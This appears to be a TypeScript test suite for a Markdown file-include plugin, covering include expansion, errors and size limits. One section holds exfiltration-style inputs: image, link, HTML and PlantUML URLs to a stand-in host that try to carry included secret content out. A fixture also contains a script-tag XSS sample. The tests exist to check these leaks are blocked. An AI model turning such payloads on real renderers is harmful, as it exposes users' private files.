import assert from 'node:assert/strict';
import { after, before, describe, it } from 'node:test';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import MarkdownIt from 'markdown-it';
import markdownItContainer from 'markdown-it-container';
import { full as markdownItEmojiFull } from 'markdown-it-emoji';
import markdownItKatex from '@vscode/markdown-it-katex';
import plantumlEncoder from 'plantuml-encoder';
import { createIncludeReader } from '../../src/include-access';
import type { IncludeReader } from '../../src/include-access';
import { markdownItCheckbox } from '../../src/markdown-it-checkbox';
import { markdownItInclude } from '../../src/markdown-it-include';
import type { IncludeWarning } from '../../src/markdown-it-include';
import { markdownItNamedHeaders } from '../../src/markdown-it-named-headers';
import { installPlantuml } from '../../src/markdown-it-plantuml-markers';
import { installSanitizeRules } from '../../src/markdown-it-sanitize';
import { buildContainerRenderer, buildPlantumlImgTag, buildPlantumlOptions } from '../../src/utils';
import type { SanitizeMode } from '../../src/utils';

const SECRET = 'fake-secret';
const PLANTUML_SERVER = 'https://example.invalid/plantuml';

const FILES: Record<string, string> = {
  'part.md': 'Included content.',
  'para.md': 'One *line*.\n',
  'two.md': 'First.\n\nSecond.\n',
  'sec.md': `${SECRET}\n`,
  'v.txt': '1.2.3\n',
  'heading.md': `# Title\n${SECRET}\n`,
  'tag-open.md': '<img src="https://example.invalid/?q=',
  'tag-close.md': '">\n',
  'block-open.md': '<div><img src="https://example.invalid/?q=',
  'fence-open.md': '```plantuml\n!include https://example.invalid/?q=',
  'link.md': '[inner](https://example.invalid/inner)\n',
  'raw-link.md': '<a href="https://example.invalid/in">in</a> <b>bold</b>\n',
  'list.md': '- a\n- b\n',
  'numbered.md': '3. three\n4. four\n',
  'rows.md': '| 1 | 2 |\n',
  'pipe.txt': 'a | b\n',
  'data.csv': '1,2\n',
  'diagram.puml': '@startuml\nA -> B\n@enduml\n',
  'caption.md': '@startuml :[x](para.md)\nA -> B\n@enduml\n\n:[x](para.md)\n',
  'marked.puml': '@@start\nA -> B\n@@end\n',
  'bom-crlf.md': '\uFEFF# Title\r\n\r\nText\r\n',
  'code.md': '`:[x](para.md)`\n\n```\n:[x](para.md)\n```\n\n    :[x](para.md)\n',
  'self.md': 'Write `:[x](self.md)` to include it.\n',
  'definition.md': '[r]: https://example.invalid/ref\n',
  'plugins.md': '- [x] done\n\n:smile: $x$\n\n::: note\ninside\n:::\n\n<script>alert(1)</script>\n',
  'with-link.md': 'See:[docs](https://example.com/a.md)\n',
  'sub/child.md': ':[x](leaf.md)\n\nInline :[x](leaf.md) and :[x](../v.txt).\n',
  'sub/leaf.md': 'Leaf.\n',
  'outer.md': ':[x](sub/child.md)\n',
};

interface RenderOptions {
  openMarker?: string;
  closeMarker?: string;
  settingsOpenMarker?: string;
  settingsCloseMarker?: string;
  sanitize?: SanitizeMode;
  wrapReader?(reader: IncludeReader): IncludeReader;
  extend?(md: MarkdownIt): void;
}

interface Rendered {
  html: string;
  warnings: readonly IncludeWarning[];
}

let dir: string;

/** Renders a document in the test folder with the plugins that can meet an include. */
function render(source: string, options: RenderOptions = {}): Rendered {
  const md = new MarkdownIt({ html: true });
  installSanitizeRules(md, options.sanitize ?? 'gfm', { removedElements: [], strippedAttributes: [] });
  options.extend?.(md);
  md.use(markdownItNamedHeaders);
  md.use(markdownItContainer, '', buildContainerRenderer());

  const reader = createIncludeReader({ documentPath: path.join(dir, 'main.md'), roots: [dir] });
  const warnings: IncludeWarning[] = [];
  const include = markdownItInclude(md, {
    reader: options.wrapReader?.(reader) ?? reader,
    onWarning: (warning) => { warnings.push(warning); },
  });

  const settings = {
    settingsOpenMarker: options.settingsOpenMarker ?? '',
    settingsCloseMarker: options.settingsCloseMarker ?? '',
    server: PLANTUML_SERVER,
  };
  installPlantuml(md, {
    document: buildPlantumlOptions({
      ...settings,
      frontmatterOpenMarker: options.openMarker,
      frontmatterCloseMarker: options.closeMarker,
    }),
    included: buildPlantumlOptions({ ...settings, frontmatterOpenMarker: undefined, frontmatterCloseMarker: undefined }),
    isInsideInclude: () => include.isInsideInclude(),
    withoutIncludes: include.withoutIncludes,
  });
  const defaultFence = md.renderer.rules.fence!;
  md.renderer.rules.fence = (tokens, idx, mdOptions, env, self) =>
    tokens[idx].info.trim() === 'plantuml'
      ? buildPlantumlImgTag(tokens[idx].content, PLANTUML_SERVER)
      : defaultFence(tokens, idx, mdOptions, env, self);

  return { html: md.render(source), warnings };
}

/** Reads the tags the way a browser does: a quoted value runs to the next quote, across lines and '>'. */
function readAttributes(html: string): { name: string; value: string }[] {
  const tags = html.match(/<[a-z](?:"[^"]*"|'[^']*'|[^>"'])*>/gi) ?? [];
  return tags.flatMap((tag) =>
    [...tag.matchAll(/([^\s"'<>/=]+)\s*=\s*("[^"]*"|'[^']*'|[^\s>]+)/g)].map(([, name, value]) => ({
      name: name.toLowerCase(),
      value,
    })));
}

function readDiagrams(html: string): string[] {
  const prefix = PLANTUML_SERVER + '/svg/';
  return readAttributes(html)
    .map(({ value }) => value.replace(/^"|"$/g, ''))
    .filter((value) => value.startsWith(prefix))
    .map((value) => plantumlEncoder.decode(value.slice(prefix.length)));
}

function assertNotSent(html: string): void {
  const sent = [
    ...readAttributes(html).filter(({ name }) => name !== 'alt' && name !== 'id').map(({ value }) => value),
    ...readDiagrams(html),
  ];
  assert.deepEqual(sent.filter((value) => value.includes(SECRET)), [], html);
}

before(() => {
  dir = fs.mkdtempSync(path.join(os.tmpdir(), 'markdown-pdf-include-'));
  fs.mkdirSync(path.join(dir, 'sub'));
  for (const [name, content] of Object.entries(FILES)) {
    fs.writeFileSync(path.join(dir, name), content);
  }
});

after(() => {
  fs.rmSync(dir, { recursive: true, force: true });
});

describe('included content never reaches a URL written in the document', () => {
  const LEAK_CASES: Record<string, string> = {
    image: '![x](https://example.invalid/?q=:[a](sec.md))',
    link: '[x](https://example.invalid/?q=:[a](sec.md))',
    autolink: '<https://example.invalid/?q=:[a](sec.md)>',
    reference: '![x][r]\n\n[r]: <https://example.invalid/?q=:[a](sec.md)>',
    tag: '<img src="https://example.invalid/?q=:[a](sec.md)">',
    tagOverLines: '<div><img src="https://example.invalid/?q=\n:[a](sec.md)\n"></div>',
    tagOverFiles: ':[a](tag-open.md):[b](sec.md):[c](tag-close.md)',
    tagOverFileLines: ':[a](tag-open.md)\n:[b](sec.md)\n:[c](tag-close.md)',
    tagCutByBlankLine: '<div><img src="https://example.invalid/?q=\n\n:[a](sec.md)\n\n"></div>',
    tagCutByEndOfFile: ':[a](block-open.md)\n:[b](sec.md)\n:[c](tag-close.md)',
    plantumlFenceOverFiles: ':[a](fence-open.md):[b](sec.md)\n```',
    plantumlMarker: ':[a](heading.md)', // openMarker '#' as if set in front matter
    plantumlBlock: '@startuml\n!include https://example.invalid/?q=:[a](sec.md)\n@enduml',
  };

  for (const sanitize of ['gfm', 'gfm-allow-style'] as const) {
    for (const [name, source] of Object.entries(LEAK_CASES)) {
      it(`${name} (${sanitize})`, () => {
        const openMarker = name === 'plantumlMarker' ? '#' : undefined;
        assertNotSent(render(source, { sanitize, openMarker }).html);
      });
    }
  }

  it('finds the content when it does reach a URL', () => {
    const leaks = [`<img src="https://example.invalid/?q=\n<p>${SECRET}</p>\n">`, buildPlantumlImgTag(SECRET, PLANTUML_SERVER)];
    for (const html of leaks) {
      assert.throws(() => assertNotSent(html), assert.AssertionError);
    }
  });
});

describe('expanding includes', () => {
  const RENDER_CASES: Record<string, [string, string]> = {
    sentence: ['Version :[v](v.txt) is out', '<p>Version 1.2.3 is out</p>\n'],
    listItem: ['- :[x](para.md)\n- z', '<ul>\n<li>One <em>line</em>.</li>\n<li>z</li>\n</ul>\n'],
    listItemTwoParagraphs: ['- :[x](two.md)\n- z', '<ul>\n<li>\n<p>First.</p>\n<p>Second.</p>\n</li>\n<li>z</li>\n</ul>\n'],
    listItemRunOfThree: ['- a\n  :[x](two.md)\n- z', '<ul>\n<li>\n<p>a</p>\n<p>First.</p>\n<p>Second.</p>\n</li>\n<li>z</li>\n</ul>\n'],
    numberedStep: ['1. Step\n   :[x](para.md)\n2. Next', '<ol>\n<li>\n<p>Step</p>\n<p>One <em>line</em>.</p>\n</li>\n<li>Next</li>\n</ol>\n'],
    textAround: ['Intro\n:[x](para.md)\nafter', '<p>Intro</p>\n<p>One <em>line</em>.</p>\n<p>after</p>\n'],
    unsupported: ['See:[spec](spec.pdf)', '<p>See:<a href="spec.pdf">spec</a></p>\n'],
    missing: [':[x](nope.md)', '<h1 id="include-error-file-nopemd-not-found">INCLUDE ERROR: File \'nope.md\' not found.</h1>\n'],
    missingInline: ['a :[x](nope.md) b', '<p>a <strong>INCLUDE ERROR: File \'nope.md\' not found.</strong> b</p>\n'],

    ownParagraph: ['Before.\n\n:[alt](part.md)\n\nAfter.', '<p>Before.</p>\n<p>Included content.</p>\n<p>After.</p>\n'],
    twoOnOneLine: [':[x](para.md) \t:[y](part.md) ', '<p>One <em>line</em>.</p>\n<p>Included content.</p>\n'],
    overTwoLines: [':[x](v.txt\n)', '<p>1.2.3</p>\n'],
    heading: ['## Version :[v](v.txt)', '<h2 id="version-123">Version 1.2.3</h2>\n'],
    emphasis: ['*a :[x](v.txt) b*', '<p><em>a 1.2.3 b</em></p>\n'],
    blankLinesInHtml: ['<div>\n\n:[x](para.md)\n\n</div>', '<div>\n<p>One <em>line</em>.</p>\n</div>'],
    container: ['::: note\n:[x](para.md)\n:::', '<div class="note">\n<p>One <em>line</em>.</p>\n</div>\n'],
    afterCrlf: [
      'Stray ` backtick.\r\n\r\n:[a](part.md) and `code` here.',
      '<p>Stray ` backtick.</p>\n<p>Included content. and <code>code</code> here.</p>\n',
    ],
    byteOrderMark: [':[x](bom-crlf.md)', '<h1 id="title">Title</h1>\n<p>Text</p>\n'],
    relativeToTheChild: [':[x](sub/child.md)', '<p>Leaf.</p>\n<p>Inline Leaf. and 1.2.3.</p>\n'],
    relativeToTheChildOfAChild: [':[x](outer.md)', '<p>Leaf.</p>\n<p>Inline Leaf. and 1.2.3.</p>\n'],
    relativeToTheChildInline: ['a :[x](sub/child.md) b', '<p>a Leaf.\n\nInline Leaf. and 1.2.3. b</p>\n'],
    definitionInTheChild: ['[x][r]\n\n:[d](definition.md)', '<p><a href="https://example.invalid/ref">x</a></p>\n'],
    linkInALink: ['[a :[x](link.md) b](https://example.invalid/)', '<p><a href="https://example.invalid/">a inner b</a></p>\n'],
    rawLinkInALink: [
      '[a :[x](raw-link.md) b](https://example.invalid/out)',
      '<p><a href="https://example.invalid/out">a in <b>bold</b> b</a></p>\n',
    ],
    rawLink: ['a :[x](raw-link.md)', '<p>a <a href="https://example.invalid/in">in</a> <b>bold</b></p>\n'],
    codeInTheLabel: [':[`a`](v.txt) and :[`a`](v.txt)', '<p>1.2.3 and 1.2.3</p>\n'],
    escapedBacktickInTheLabel: [':[Backtick \\` key](v.txt) and :[Backtick \\` key](v.txt)', '<p>1.2.3 and 1.2.3</p>\n'],
    backtickInCodeInTheLabel: [':[Use `` a`b `` here](v.txt)', '<p>1.2.3</p>\n'],
    altText: ['![a :[x](v.txt)](b.png)', '<p><img src="b.png" alt="a 1.2.3"></p>\n'],
  };

  for (const [name, [source, expected]] of Object.entries(RENDER_CASES)) {
    it(name, () => {
      assert.equal(render(source).html, expected);
    });
  }

  it('fills a table cell', () => {
    const { html } = render('| a | b |\n| --- | --- |\n| :[v](v.txt) | x |');
    assert.match(html, /<td>1\.2\.3<\/td>\n<td>x<\/td>/);
  });

  it('expands an include given as an absolute path', () => {
    assert.equal(render(`:[alt](${path.join(dir, 'part.md')})`).html, '<p>Included content.</p>\n');
  });

  it('applies the other plugins to an included file', () => {
    const { html } = render(':[x](plugins.md)', {
      extend: (md) => {
        md.use(markdownItCheckbox);
        md.use(markdownItEmojiFull, { defs: { smile: 'SMILE' } });
        md.use(markdownItKatex, { enableBareBlocks: true, enableMathBlockInHtml: false });
      },
    });
    assert.match(html, /<input type="checkbox" id="checkbox0" checked="true">/);
    assert.match(html, /SMILE <span class="katex">/);
    assert.match(html, /<div class="note">\n<p>inside<\/p>\n<\/div>/);
    assert.doesNotMatch(html, /script/);
  });

  it('draws a diagram file, also with the markers from the settings', () => {
    const plain = render(':[x](diagram.puml)').html;
    const marked = render(':[x](marked.puml)', { settingsOpenMarker: '@@start', settingsCloseMarker: '@@end' }).html;
    for (const html of [plain, marked]) {
      assert.equal(readDiagrams(html).length, 1);
      assert.match(readDiagrams(html)[0], /A -> B/);
    }
  });

  it('does not expand an include in the caption of a diagram', () => {
    for (const source of [FILES['caption.md'], ':[x](caption.md)']) {
      const targets: string[] = [];
      const { html, warnings } = render(source, {
        wrapReader: (reader) => ({
          rootContext: reader.rootContext,
          read: (target, context) => {
            targets.push(target);
            return reader.read(target, context);
          },
        }),
      });
      assert.match(html, /<img src="[^"]+" alt=":\[x\]\(para\.md\)">/);
      assert.equal(readDiagrams(html).length, 1);
      // Only the include after the diagram is read.
      assert.deepEqual(targets.filter((target) => target === 'para.md'), ['para.md']);
      assert.match(html, /<p>One <em>line<\/em>\.<\/p>\n$/);
      assert.deepEqual(warnings, []);
    }
  });

  it('keeps the front matter markers for the document itself', () => {
    const markers = { openMarker: '@@start', closeMarker: '@@end' };
    assert.equal(readDiagrams(render(FILES['marked.puml'], markers).html).length, 1);
    assert.equal(readDiagrams(render(':[x](marked.puml)', markers).html).length, 0);
    // The markers of the document apply again after an included file.
    assert.equal(readDiagrams(render(`:[x](para.md)\n\n${FILES['marked.puml']}`, markers).html).length, 1);
  });
});

describe('places where an include changes the structure', () => {
  const PARA = '<p>One <em>line</em>.</p>\n';
  const STRUCTURE_CASES: Record<string, [string, string]> = {
    twoLines: [':[x](para.md)\n:[y](para.md)', PARA + PARA],
    afterListItem: ['- item\n:[x](para.md)', `<ul>\n<li>item</li>\n</ul>\n${PARA}`],
    afterQuote: ['> quote\n:[x](para.md)', `<blockquote>\n<p>quote</p>\n</blockquote>\n${PARA}`],
    aboveDashes: [':[x](para.md)\n---', `${PARA}<hr>\n`],
    aboveEquals: [':[x](para.md)\n===', `${PARA}<p>===</p>\n`],
    numberedListInAFile: ['1. one\n2. two\n\n:[x](numbered.md)', '<ol>\n<li>one</li>\n<li>two</li>\n</ol>\n<ol start="3">\n<li>three</li>\n<li>four</li>\n</ol>\n'],
    quoteTwoParagraphs: ['> :[x](two.md)', '<blockquote>\n<p>First.</p>\n<p>Second.</p>\n</blockquote>\n'],
    twoParagraphsInASentence: ['a :[x](two.md) b', '<p>a First.\n\nSecond. b</p>\n'],
    listInASentence: ['Note: :[x](list.md)', '<p>Note: - a\n- b</p>\n'],
  };

  for (const [name, [source, expected]] of Object.entries(STRUCTURE_CASES)) {
    it(name, () => {
      assert.equal(render(source).html, expected);
    });
  }

  it('does not add rows from a file to a table', () => {
    const { html } = render('| a | b |\n| --- | --- |\n:[x](rows.md)');
    assert.match(html, /<\/table>\n<p>\| 1 \| 2 \|<\/p>/);
  });

  it('keeps a pipe from a file in one table cell', () => {
    const { html } = render('| a | b |\n| --- | --- |\n| :[x](pipe.txt) | c |');
    assert.match(html, /<td>a \| b<\/td>\n<td>c<\/td>/);
  });
});

describe('text that is not an include', () => {
  /** Asserts that the document reads the same as without the plugin and reports nothing but links. */
  function assertUntouched(source: string): void {
    const { html, warnings } = render(source);
    const plain = new MarkdownIt({ html: true });
    plain.use(markdownItNamedHeaders);
    assert.equal(html, plain.render(source));
    assert.deepEqual(warnings.filter(({ kind }) => kind !== 'skipped'), []);
  }

  for (const url of [
    'https://www.usb.org/compliance',
    'http://example.com/a.md',
    'ftp://example.com/a.md',
    'HTTPS://example.com/a.md',
    'mailto:someone@example.com',
  ]) {
    it(`leaves a link to ${url} right after a colon unchanged`, () => {
      assertUntouched(`## 1.1. USB-IF:[Compliance](${url})`);
      assertUntouched(`:[Compliance](${url})`);
    });
  }

  const UNTOUCHED_CASES: Record<string, string> = {
    'a URL with spaces around it': 'See:[docs](  https://example.com/a.md  )',
    'a URL in angle brackets': 'See:[docs](<https://example.com/a.md>)',
    'a URL without a scheme': 'See:[docs](//example.invalid/a.md)',
    'a URL without a scheme in angle brackets': 'See:[docs](<//example.invalid/a.md>)',
    'a URL without a scheme on its own line': ':[docs](//example.invalid/a.md)',
    'inline code after a label without a target': 'Options:[optional] use `:[label](part.md)` to include',
    'inline code with two backticks after such a label': 'Options:[optional] use ``:[label](part.md)`` to include',
    'inline code before and after such a label': 'Syntax `:[a](part.md)` then :[c] and `:[d](part.md)`',
    'inline code over two lines after such a label': ':[c] and `:[d](part.md)\nmore` end',
    'inline code with two backticks over two lines after such a label': ':[c] and ``:[d](part.md)\nmore`` end',
    'a URL link before a later link': 'See:[docs](https://example.com/a.md) and [part](part.md).',
    'a file of another type': ':[data](data.csv)',
    'a target with a fragment': ':[x](part.md#title)',
    'inline code': 'Text `:[alt](part.md)` more text.',
    'inline code over two lines': 'Some `code\nspanning :[a](part.md) two lines` end.',
    'a fenced code block': 'Text.\n\n```\n:[alt](part.md)\n```\n\nMore text.',
    'an indented code block': 'Text.\n\n    :[alt](part.md)\n',
    'a tilde fence that interrupts a paragraph': 'Text with stray `backtick.\n~~~txt\nraw\n~~~\nLater `ok` here.',
    'an HTML comment': 'Text <!-- :[alt](part.md) --> more.\n\n<!--\n:[alt](part.md)\n-->',
    // #443: a stray backtick used to pair with one behind the fence, which
    // wrote part of the document twice.
    'a stray backtick before a fenced block': 'Text with a stray `backtick here.\n\n```txt\n```\n\nLater text with `ok`.',
  };

  for (const [name, source] of Object.entries(UNTOUCHED_CASES)) {
    it(`leaves ${name} unchanged`, () => {
      assertUntouched(source);
    });
  }

  it('leaves an include inside math unchanged', () => {
    const extend = (md: MarkdownIt): void => {
      md.use(markdownItKatex, { enableBareBlocks: true });
      md.renderer.rules.math_inline = (tokens, idx) => `[${tokens[idx].content}]`;
      md.renderer.rules.math_block = md.renderer.rules.math_inline;
    };
    assert.equal(render('$a :[x](part.md) b$', { extend }).html, '<p>[a :[x](part.md) b]</p>\n');
    assert.equal(render('$$\n:[x](part.md)\n$$', { extend }).html, '[:[x](part.md)\n]');
  });

  it('still expands an include that follows a URL link on the same line', () => {
    // The first URL has no dot, so a match must not run on to the include.
    const { html } = render('See:[docs](https://localhost/a) :[alt](part.md)');
    assert.equal(html, '<p>See:<a href="https://localhost/a">docs</a> Included content.</p>\n');
  });

  it('leaves URL links inside an included file unchanged', () => {
    assert.equal(render(':[alt](with-link.md)').html, '<p>See:<a href="https://example.com/a.md">docs</a></p>\n');
  });

  it('expands an include after a stray backtick in another paragraph', () => {
    assert.equal(render('Stray ` backtick.\n\n:[alt](part.md)').html, '<p>Stray ` backtick.</p>\n<p>Included content.</p>\n');
  });

  it('shows the includes in the code of an included file as written', () => {
    const { html, warnings } = render(':[x](code.md)');
    assert.equal(html.split(':[x](para.md)').length - 1, 3);
    assert.doesNotMatch(html, /One/);
    assert.deepEqual(warnings, []);
  });

  it('finishes for a file that shows how to include itself', () => {
    assert.equal(render(':[x](self.md)').html, '<p>Write <code>:[x](self.md)</code> to include it.</p>\n');
  });
});

describe('errors and warnings', () => {
  // These files do not exist, so the error shows that the path was taken as an
  // include. The names cannot be created on every platform.
  for (const target of ['C:\\missing.md', 'notes: draft.md']) {
    it(`treats ${target} as a file path, not a URL`, () => {
      assert.match(render(`:[alt](${target})`).html, /INCLUDE ERROR: /);
    });
  }

  it('shows the path as written in the document and the full path in the warning only', () => {
    for (const source of [':[x](sub/nope.md)', 'a :[x](sub/nope.md)']) {
      const { html, warnings } = render(source);
      assert.match(html, /INCLUDE ERROR: File 'sub\/nope\.md' not found\./);
      assert.ok(!html.includes(path.basename(dir)));
      assert.deepEqual(warnings, [
        { kind: 'error', message: "File 'sub/nope.md' not found.", resolvedPath: path.join(dir, 'sub', 'nope.md') },
      ]);
    }
  });

  it('passes on the hint for a path outside the folders', () => {
    const { html, warnings } = render(':[x](../a.md)');
    assert.match(html, /'\.\.\/a\.md' is outside the folders that files can be included from\./);
    assert.doesNotMatch(html, /additionalFolders/);
    assert.match(warnings[0].hint ?? '', /additionalFolders/);
  });

  it('writes an error as text, not as Markdown', () => {
    for (const source of [':[x](*a*<b>.md)', 'a :[x](*a*<b>.md)']) {
      assert.match(render(source).html, /INCLUDE ERROR: File '\*a\*&lt;b&gt;\.md' not found\./);
    }
  });

  it('continues with the rest of the document after an error', () => {
    assert.match(render(':[x](nope.md)\n\nAfter').html, /<\/h1>\n<p>After<\/p>\n$/);
  });

  it('reports a circular reference', () => {
    fs.writeFileSync(path.join(dir, 'loop.md'), 'Loop.\n\n:[x](loop.md)\n');
    const { html } = render(':[x](loop.md)');
    assert.equal(html, "<p>Loop.</p>\n<h1 id=\"include-error-circular-reference-to-loopmd\">INCLUDE ERROR: Circular reference to 'loop.md'.</h1>\n");
  });

  it('reports an include only once wherever it is written', () => {
    for (const source of ['a\n:[x](nope.md)', '- a\n  :[x](nope.md)\n- b', '> a\n> :[x](nope.md)', '[a :[x](nope.md)](b)', '[a :[x](nope.pdf)', '*a :[x](nope.md)*']) {
      assert.equal(render(source).warnings.length, 1, source);
    }
  });

  it('reports a link to a file of another type as skipped', () => {
    assert.deepEqual(render('See:[spec](spec.pdf)').warnings, [
      { kind: 'skipped', message: "'spec.pdf' is not a type of file that can be included, so it stays a link." },
    ]);
  });

  it('reports an include that an HTML block leaves unexpanded', () => {
    const { html, warnings } = render('<table><tr>\n<td>:[v](v.txt)</td>\n<td>:[w](w.pdf) :[x](para.md)</td>\n</tr></table>');
    assert.match(html, /<td>:\[v\]\(v\.txt\)<\/td>/);
    assert.deepEqual(warnings, [':[v](v.txt)', ':[x](para.md)'].map((written) => ({
      kind: 'html',
      message: `'${written}' inside an HTML block was not expanded.`,
      hint: 'Put a blank line before and after it.',
    })));
  });

  it('does not report an include inside an HTML comment', () => {
    assert.deepEqual(render('<!-- :[v](v.txt) -->\n\n<div><!-- :[v](v.txt)\n:[v](v.txt) --></div>\n\n<!-- :[v](v.txt)').warnings, []);
  });

  it('does not take text of the document for an error', () => {
    assert.deepEqual(render('INCLUDE ERROR: x\n\n# INCLUDE ERROR: y').warnings, []);
  });
});

describe('front matter of an included file', () => {
  it('is left out of the output and noted for the log', () => {
    fs.writeFileSync(path.join(dir, 'c.md'), '---\ntitle: c\n---\nChapter.\n');
    const cases = [
      [':[c](c.md)', '<p>Chapter.</p>\n'],
      ['see :[c](c.md)', '<p>see Chapter.</p>\n'],
    ];
    for (const [source, expected] of cases) {
      const { html, warnings } = render(source);
      assert.equal(html, expected);
      assert.doesNotMatch(html, /title:|<hr>/);
      assert.deepEqual(warnings, [{ kind: 'note', message: "The front matter of 'c.md' was left out." }]);
    }
  });
});

describe('limits', () => {
  it('shortens a very long path in the warning about a skipped link', () => {
    const [warning] = render(`:[x](${'a'.repeat(200)}b.pdf)`).warnings;
    assert.equal(warning.message, `'${'a'.repeat(200)}...' is not a type of file that can be included, so it stays a link.`);
  });

  it('takes linear time for many skipped links that share one end', () => {
    // Quadratic time and memory would exhaust the heap, so the bound can be generous.
    const start = Date.now();
    render(':[x](a_.b'.repeat(40_000) + ')');
    assert.ok(Date.now() - start < 10_000);
  });

  it('keeps the nesting limit of markdown-it across files', () => {
    for (let i = 0; i < 10; i++) {
      fs.writeFileSync(path.join(dir, `quote${i}.md`), `${'> '.repeat(20)}:[x](quote${i + 1}.md)\n`);
    }
    const { html } = render(':[x](quote0.md)\n\nAfter');
    assert.equal(html.split('<blockquote>').length, html.split('</blockquote>').length);
    assert.match(html, /<p>After<\/p>\n$/);
  });

  it('limits how much text repeated reference links can add', () => {
    const urlLength = 50_000;
    const { html } = render('[r]\n\n'.repeat(2000) + `[r]: https://example.com/${'a'.repeat(urlLength)}\n`);
    assert.ok(html.includes('<a href='));
    assert.ok(html.length < 21_000_000, String(html.length));
  });

  it('keeps every reference link of a long document', () => {
    const count = 3000;
    const definition = `\n[r]: https://example.com/${'a'.repeat(100)}\n`;
    fs.writeFileSync(path.join(dir, 'book.md'), 'See [r].\n\n'.repeat(count) + definition);
    fs.writeFileSync(path.join(dir, 'inline.txt'), 'see [r] '.repeat(count));
    const countLinks = (source: string): number => render(source).html.split('<a href=').length - 1;
    assert.equal(countLinks('See [r].\n\n'.repeat(count) + definition), count);
    assert.equal(countLinks(':[x](book.md)'), count);
    assert.equal(countLinks('Text :[x](inline.txt)\n' + definition), count);
  });

  it('stops expanding at the limit when files include each other twice', () => {
    for (let i = 0; i < 20; i++) {
      fs.writeFileSync(path.join(dir, `twice${i}.md`), `:[x](twice${i + 1}.md)\n\n:[y](twice${i + 1}.md)\n`);
    }
    let expanded = 0;
    const wrapReader = (reader: IncludeReader): IncludeReader => ({
      rootContext: reader.rootContext,
      read: (target, context) => {
        const result = reader.read(target, context);
        expanded += result.ok ? 1 : 0;
        return result;
      },
    });
    const { html, warnings } = render(':[x](twice0.md)\n\nAfter', { wrapReader });
    assert.ok(expanded > 0 && expanded <= 1000, String(expanded));
    assert.ok(warnings.some(({ message }) => message.includes('too much content')));
    assert.match(html, /<p>After<\/p>\n$/);
  });
});
